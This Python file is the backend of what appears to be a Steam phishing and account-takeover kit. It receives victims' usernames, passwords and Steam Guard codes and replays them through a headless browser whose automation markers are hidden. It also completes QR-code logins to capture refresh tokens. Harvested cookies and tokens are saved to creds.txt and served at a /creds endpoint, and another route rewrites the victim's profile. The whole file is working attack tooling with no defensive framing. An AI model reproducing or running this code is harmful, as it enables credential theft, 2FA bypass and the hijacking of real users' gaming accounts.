import json
import os
import datetime
import socketserver
import urllib.parse
import threading
import time
import secrets
import base64
import requests
import re
import subprocess
from http.server import BaseHTTPRequestHandler, HTTPServer
from cryptography.hazmat.primitives.asymmetric import rsa, padding

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CREDS_FILE = os.path.join(BASE_DIR, 'creds.txt')
last_cred = {}
qr_sessions = {}
pending_logins = {}

QR_START = 'https://api.steampowered.com/IAuthenticationService/BeginAuthSessionViaQR/v1/?format=json'

HEADERS = {
    'Content-Type': 'application/json',
    'Accept': 'application/json',
    'Origin': 'https://store.steampowered.com',
    'Referer': 'https://store.steampowered.com/',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
}

class ThreadedHTTPServer(socketserver.ThreadingMixIn, HTTPServer):
    daemon_threads = True
    allow_reuse_address = True

def steam_post(url, payload):
    for attempt in range(3):
        try:
            r = requests.post(url, json=payload, headers=HEADERS, timeout=20)
            r.raise_for_status()
            return r.json()
        except Exception as e:
            if attempt == 2:
                raise
            time.sleep(1)

def rsa_encrypt_password(password: str, mod_hex: str, exp_hex: str) -> str:
    n = int(mod_hex, 16); e = int(exp_hex, 16)
    pub = rsa.RSAPublicNumbers(e, n).public_key()
    return base64.b64encode(pub.encrypt(password.encode('utf-8'), padding.PKCS1v15())).decode('ascii')

def extract_steamid(cookies):
    for c in cookies:
        if c.get('name') == 'steamLoginSecure':
            v = c.get('value', '')
            parts = v.split('%7C%7C') if '%7C%7C' in v else v.split('||')
            if parts and parts[0].isdigit():
                return parts[0]
    return None

def do_community_sso(login_cookies):
    s = requests.Session()
    s.headers.update({'User-Agent': HEADERS['User-Agent']})

    login_secure = next((c['value'] for c in login_cookies if c['name'] == 'steamLoginSecure'), None)

    if login_secure:
        s.headers['Cookie'] = f'steamLoginSecure={login_secure}'
    else:
        for c in login_cookies:
            try:
                s.cookies.set(c['name'], c['value'], domain=c.get('domain', 'store.steampowered.com'), path='/')
            except Exception:
                pass

    try:
        r = s.get('https://steamcommunity.com/', timeout=20, allow_redirects=True)
        print(f"[sso] GET community -> {r.status_code}, url={r.url[:80]}")
    except Exception as e:
        print(f"[sso] error: {e}")

    merged = {}
    for c in s.cookies:
        key = c.name
        if key not in merged or 'steamcommunity' in c.domain:
            merged[key] = {'name': c.name, 'value': c.value, 'domain': c.domain, 'path': c.path, 'secure': True, 'httpOnly': True, 'sameSite': 'no_restriction', 'session': False}

    for c in login_cookies:
        key = c['name']
        if key not in merged:
            merged[key] = c

    return list(merged.values())

def fetch_profile(steamid, cookies=None):
    # 1. Пробуем через Node.js библиотеку
    if cookies:
        temp_cookie_file = os.path.join(BASE_DIR, 'temp_profile_cookies.json')
        try:
            with open(temp_cookie_file, 'w', encoding='utf-8') as f:
                json.dump(cookies, f)

            script_path = os.path.join(BASE_DIR, 'get_profile.js')
            result = subprocess.run(
                ['node', script_path, temp_cookie_file, steamid],
                capture_output=True, text=True, timeout=15, cwd=BASE_DIR
            )

            if result.stdout.strip():
                res = json.loads(result.stdout.strip())
                if res.get('success'):
                    print(f"[profile] Node.js OK: {res.get('nick')}")
                    return {'nick': res.get('nick', ''), 'avatar': res.get('avatar', '')}
        except Exception as e:
            print(f"[profile] Node.js error: {e}")
        finally:
            if os.path.exists(temp_cookie_file):
                os.remove(temp_cookie_file)

    # 2. Fallback на requests
    headers = {'User-Agent': HEADERS['User-Agent']}
    if cookies:
        merged = {}
        for c in cookies:
            n = c.get('name')
            if n not in merged or 'steamcommunity' in c.get('domain', ''):
                merged[n] = c.get('value', '')
        headers['Cookie'] = '; '.join([f"{k}={v}" for k, v in merged.items()])

    try:
        r = requests.get(f"https://steamcommunity.com/profiles/{steamid}/", headers=headers, timeout=15)
        print(f"[profile] Fallback HTML status={r.status_code}")
        if r.status_code == 200:
            avatar_m = re.search(r'<meta property="og:image" content="(.*?)">', r.text) or re.search(r'<link rel="image_src" href="(.*?)">', r.text)
            avatar = avatar_m.group(1) if avatar_m else ''
            if avatar and '_medium' in avatar: avatar = avatar.replace('_medium', '_full')

            nick_m = re.search(r'<title>Steam Community :: (.*?)</title>', r.text)
            nick = nick_m.group(1).strip() if nick_m else ''

            if nick and avatar and nick != 'Steam Community':
                return {'nick': nick, 'avatar': avatar}
    except Exception as e:
        print(f"[profile] Fallback error: {e}")

    return {'nick': '', 'avatar': ''}

def steam_login_attempt(username, password, twofactorcode='', emailauth='', redir=''):
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC

    opts = Options()
    opts.add_argument('--headless=new')
    opts.add_argument('--disable-blink-features=AutomationControlled')
    opts.add_argument('--no-sandbox')
    opts.add_argument('--disable-dev-shm-usage')
    opts.add_argument('--window-size=1280,800')
    opts.page_load_strategy = 'eager'
    opts.add_experimental_option("excludeSwitches", ["enable-automation"])
    opts.add_experimental_option('useAutomationExtension', False)

    driver = webdriver.Chrome(options=opts)
    driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")

    try:
        driver.get('https://store.steampowered.com/login/')
        time.sleep(2)
        WebDriverWait(driver, 15).until(EC.presence_of_element_located((By.CSS_SELECTOR, 'input[type="password"]')))
        time.sleep(1)

        filled = driver.execute_script("""
            function setVal(el, val) {
                var setter = Object.getOwnPropertyDescriptor(Object.getPrototypeOf(el), 'value').set;
                setter.call(el, val);
                el.dispatchEvent(new Event('input', {bubbles: true}));
                el.dispatchEvent(new Event('change', {bubbles: true}));
            }
            var inputs = document.querySelectorAll('input[type="text"]');
            var loginEl = null;
            for (var i=0; i<inputs.length; i++) {
                if (inputs[i].name === 'term') continue;
                if (!inputs[i].offsetParent) continue;
                loginEl = inputs[i]; break;
            }
            var passEl = document.querySelector('input[type="password"]');
            if (!loginEl || !passEl) return {ok: false};
            setVal(loginEl, arguments[0]);
            setVal(passEl, arguments[1]);
            return {ok: true};
        """, username, password)
        if not filled or not filled.get('ok'):
            driver.quit()
            return {'error': 'fill failed'}

        time.sleep(1)
        buttons = driver.find_elements(By.CSS_SELECTOR, 'button[type="submit"]')
        login_btn = next((b for b in buttons if any(x in (b.text or '').lower() for x in ('войти', 'sign in', 'login'))), buttons[-1] if buttons else None)
        if not login_btn:
            driver.quit()
            return {'error': 'login button not found'}

        driver.execute_script("arguments[0].click();", login_btn)
        old_url = driver.current_url
        url = old_url
        for i in range(30):
            time.sleep(0.5)
            url = driver.current_url
            if url != old_url or driver.find_elements(By.CSS_SELECTOR, 'input[maxlength="1"]'): break

        page = driver.page_source.lower()
        if driver.find_elements(By.CSS_SELECTOR, 'input[maxlength="1"]') or 'twofactor' in url or 'emailauth' in url:
            driver.quit()
            return {'need_guard': True, 'mode': 'mobile' if 'twofactor' in url else 'email'}

        if 'проверьте свой пароль' in page or 'check your password' in page:
            driver.quit()
            return {'error': 'invalid password'}

        if 'store.steampowered.com' in url and 'login' not in url and 'search' not in url:
            cookies = [{'name': c['name'], 'value': c['value'], 'domain': c['domain'], 'path': c['path']} for c in driver.get_cookies()]
            driver.quit()
            return {'success': True, 'transfer_url': url, 'cookies': cookies}

        driver.quit()
        return {'error': f'unknown state: {url}'}
    except Exception as e:
        try: driver.save_screenshot('selenium_error.png')
        except: pass
        driver.quit()
        return {'error': f'selenium: {e}'}

def steam_update_profile_selenium(cookies, nickname, summary):
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    import time

    opts = Options()
    opts.add_argument('--headless=new')
    opts.add_argument('--disable-blink-features=AutomationControlled')
    opts.add_argument('--no-sandbox')
    opts.add_argument('--disable-dev-shm-usage')
    opts.add_argument('--window-size=1280,800')
    opts.page_load_strategy = 'eager'
    opts.add_experimental_option("excludeSwitches", ["enable-automation"])
    opts.add_experimental_option('useAutomationExtension', False)

    driver = webdriver.Chrome(options=opts)
    driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")

    try:
        driver.get('https://steamcommunity.com/')
        time.sleep(1)
        driver.delete_all_cookies()

        for c in cookies:
            try:
                driver.add_cookie({
                    'name': c['name'],
                    'value': c['value'],
                    'path': c.get('path', '/'),
                    'secure': c.get('secure', True)
                })
            except Exception:
                pass

        driver.get('https://steamcommunity.com/my/edit/info')
        time.sleep(2)

        if 'login' in driver.current_url or 'openid' in driver.current_url:
            return False, "Cookies invalid (redirected to login)"

        nick_in = WebDriverWait(driver, 10).until(EC.presence_of_element_located((By.ID, 'personaName')))
        nick_in.clear()
        nick_in.send_keys(nickname)

        sum_in = driver.find_element(By.ID, 'summary')
        sum_in.clear()
        sum_in.send_keys(summary)

        save_btn = driver.find_element(By.XPATH, "//button[contains(@class, 'DialogButton') and (contains(text(), 'Сохранить') or contains(text(), 'Save'))]")
        save_btn.click()
        time.sleep(3)
        return True, "Success"
    except Exception as e:
        print(f"[selenium update] error: {e}")
        return False, str(e)
    finally:
        driver.quit()

def finalize_login(refresh_token, steamid):
    sessionid = secrets.token_hex(12)
    try:
        script_path = os.path.join(BASE_DIR, 'get_cookies.js')
        result = subprocess.run(['node', script_path, refresh_token], capture_output=True, text=True, timeout=30, stdin=subprocess.DEVNULL, cwd=BASE_DIR)
        if result.returncode != 0: return {'sessionid': sessionid, 'cookies': []}
        cookies_raw = json.loads(result.stdout)
        out = []
        for c in cookies_raw:
            parts = c.split(';')
            nv = parts[0].split('=', 1)
            name = nv[0].strip()
            value = nv[1].strip() if len(nv) > 1 else ''
            domain = 'store.steampowered.com'
            path = '/'
            for p in parts[1:]:
                p = p.strip()
                if p.lower().startswith('domain='): domain = p[7:].lstrip('.')
                elif p.lower().startswith('path='): path = p[5:]
            out.append({'domain': domain, 'name': name, 'path': path, 'value': value, 'secure': True, 'httpOnly': True, 'sameSite': 'no_restriction', 'session': False})
        return {'sessionid': sessionid, 'cookies': out, 'steamid': steamid}
    except Exception:
        return {'sessionid': sessionid, 'cookies': []}

def poll_qr(client_id, request_id):
    global last_cred
    key = str(client_id)
    entry = qr_sessions.get(key)
    if not entry: return
    while entry.get('status') == 'pending':
        time.sleep(entry.get('interval', 5))
        try:
            r = requests.post('https://api.steampowered.com/IAuthenticationService/PollAuthSessionStatus/v1/?format=json',
                              data={'client_id': key, 'request_id': request_id},
                              headers={'Origin': 'https://store.steampowered.com', 'Referer': 'https://store.steampowered.com/', 'User-Agent': HEADERS['User-Agent']}, timeout=20)
            res = r.json()
            token = res.get('response', {}).get('refresh_token')
            if token:
                sid = res.get('response', {}).get('steamid') or '0'
                if sid == '0':
                    try:
                        p = token.split('.')[1]; p += '=' * (-len(p) % 4)
                        sid = json.loads(base64.b64decode(p).decode()).get('sub') or '0'
                    except Exception: pass

                fin = finalize_login(token, sid)
                full_cookies = do_community_sso(fin.get('cookies', []))
                real_sid = extract_steamid(full_cookies) or sid

                prof = fetch_profile(real_sid, full_cookies)

                entry['status'] = 'ok'
                entry['cookies'] = full_cookies
                last_cred = {'type': 'qr', 'steamid': real_sid, 'nick': prof.get('nick', ''), 'avatar': prof.get('avatar', ''), 'refresh_token': token, 'cookies': full_cookies, 'time': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'), 'timestamp': int(time.time() * 1000)}
                with open(CREDS_FILE, 'a', encoding='utf-8') as f:
                    f.write(json.dumps(last_cred, ensure_ascii=False) + '\n')
                return
        except Exception as e:
            pass

class Handler(BaseHTTPRequestHandler):
    def _cors(self):
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'POST, OPTIONS, GET')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')

    def do_OPTIONS(self):
        self.send_response(200); self._cors(); self.end_headers()

    def do_GET(self):
        if self.path == '/completed':
            self.reply(200, {'accounts': [last_cred] if last_cred else []})
        elif self.path == '/creds':
            creds = []
            if os.path.exists(CREDS_FILE):
                with open(CREDS_FILE, 'r', encoding='utf-8') as f:
                    for line in f:
                        if line.strip():
                            try: creds.append(json.loads(line))
                            except: pass
            self.reply(200, {'creds': creds})
        elif self.path.startswith('/qr/poll'):
            qs = urllib.parse.urlparse(self.path).query
            cid = str(urllib.parse.parse_qs(qs).get('client_id', [''])[0])
            entry = qr_sessions.get(cid)
            if not entry: self.reply(200, {'status': 'pending', 'cookies': []})
            else: self.reply(200, {'status': entry['status'], 'cookies': entry.get('cookies', [])})
        else:
            self.reply(200, {'ok': True})

    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        try: data = json.loads(self.rfile.read(length).decode('utf-8', errors='ignore') or '{}')
        except Exception: data = {}
        if self.path == '/qr/start': self.handle_qr_start(data)
        elif self.path == '/login': self.handle_login(data)
        elif self.path == '/login/guard': self.handle_guard(data)
        elif self.path == '/update-profile': self.handle_update_profile(data)
        else: self.reply(404, {'error': 'not found'})

    def handle_login(self, data):
        global last_cred
        login = (data.get('login') or data.get('username') or '').strip()
        password = data.get('password') or ''
        if not login or not password:
            self.reply(400, {'status': 'fail', 'error': 'missing fields'}); return

        res = steam_login_attempt(login, password)
        if res.get('error'):
            self.reply(502, {'status': 'fail', 'error': res['error']}); return
        if res.get('need_guard'):
            lid = secrets.token_hex(8)
            pending_logins[lid] = {'username': login, 'password': password, 'mode': res.get('mode', 'mobile')}
            self.reply(200, {'status': 'need_guard', 'login_id': lid, 'username': login, 'mode': res.get('mode', 'mobile')}); return

        if res.get('success'):
            full_cookies = do_community_sso(res.get('cookies', []))
            real_sid = extract_steamid(full_cookies) or res.get('steamid') or ''
            prof = fetch_profile(real_sid, full_cookies) if real_sid else {'nick': '', 'avatar': ''}
            last_cred = {'type': 'password', 'login': login, 'steamid': real_sid, 'nick': prof.get('nick', ''), 'avatar': prof.get('avatar', ''), 'cookies': full_cookies, 'time': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'), 'timestamp': int(time.time() * 1000)}
            with open(CREDS_FILE, 'a', encoding='utf-8') as f: f.write(json.dumps(last_cred, ensure_ascii=False) + '\n')
            self.reply(200, {'status': 'ok', 'redirect': res.get('transfer_url', 'https://store.steampowered.com/'), 'cookies': full_cookies}); return
        self.reply(200, {'status': 'fail', 'error': res.get('message', 'login failed')})

    def handle_guard(self, data):
        global last_cred
        lid = data.get('login_id')
        code = (data.get('code') or '').strip()
        entry = pending_logins.get(lid)
        if not entry or not code:
            self.reply(400, {'status': 'fail', 'error': 'bad request'}); return
        kwargs = {'username': entry['username'], 'password': entry['password']}
        if entry.get('mode') == 'mobile': kwargs['twofactorcode'] = code
        else: kwargs['emailauth'] = code
        res = steam_login_attempt(**kwargs)
        if res.get('success'):
            full_cookies = do_community_sso(res.get('cookies', []))
            real_sid = extract_steamid(full_cookies) or res.get('steamid') or ''
            prof = fetch_profile(real_sid, full_cookies) if real_sid else {'nick': '', 'avatar': ''}
            last_cred = {'type': 'guard', 'login': entry['username'], 'steamid': real_sid, 'nick': prof.get('nick', ''), 'avatar': prof.get('avatar', ''), 'cookies': full_cookies, 'time': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'), 'timestamp': int(time.time() * 1000)}
            with open(CREDS_FILE, 'a', encoding='utf-8') as f: f.write(json.dumps(last_cred, ensure_ascii=False) + '\n')
            self.reply(200, {'status': 'ok', 'redirect': res.get('transfer_url', 'https://store.steampowered.com/'), 'cookies': full_cookies})
        else:
            self.reply(200, {'status': 'fail', 'error': res.get('error', 'invalid code')})

    def handle_update_profile(self, data):
        cookies = data.get('cookies', [])
        nickname = data.get('nickname', '')
        summary = data.get('summary', '')

        if not cookies:
            self.reply(400, {'success': False, 'error': 'no cookies provided'}); return

        merged = {}
        for c in cookies:
            if c['name'] not in merged or 'steamcommunity' in c.get('domain', ''):
                merged[c['name']] = c

        deduped = list(merged.values())

        print(f"[update] Starting Selenium profile update for {nickname}")
        success, msg = steam_update_profile_selenium(deduped, nickname, summary)
        if success:
            print(f"[update] Success")
            self.reply(200, {'success': True})
        else:
            print(f"[update] Failed: {msg}")
            self.reply(200, {'success': False, 'error': msg})

    def handle_qr_start(self, data):
        try:
            res = steam_post(QR_START, {'device_details': {'device_friendly_name': 'Chrome', 'platform_type': 3, 'os_type': 20, 'gaming_device_type': 1, 'client_count': 1}, 'website_id': 'Community'})
        except Exception as e:
            self.reply(502, {'error': str(e)}); return
        r = res.get('response', {})
        cid = str(r.get('client_id') or ''); rid = str(r.get('request_id') or '')
        if not cid or not rid:
            self.reply(502, {'error': 'bad response'}); return
        qr_sessions[cid] = {'request_id': rid, 'interval': r.get('interval', 5), 'status': 'pending'}
        threading.Thread(target=poll_qr, args=(cid, rid), daemon=True).start()
        self.reply(200, {'client_id': cid, 'challenge_url': r.get('challenge_url'), 'interval': r.get('interval', 5)})

    def reply(self, code, obj):
        try:
            body = json.dumps(obj).encode()
            self.send_response(code); self._cors()
            self.send_header('Content-Type', 'application/json')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers(); self.wfile.write(body)
        except Exception: pass

    def log_message(self, fmt, *args):
        print(f"[backend] {self.address_string()} - {fmt % args}")

if __name__ == '__main__':
    print('backend on http://localhost:8082')
    ThreadedHTTPServer(('127.0.0.1', 8082), Handler).serve_forever()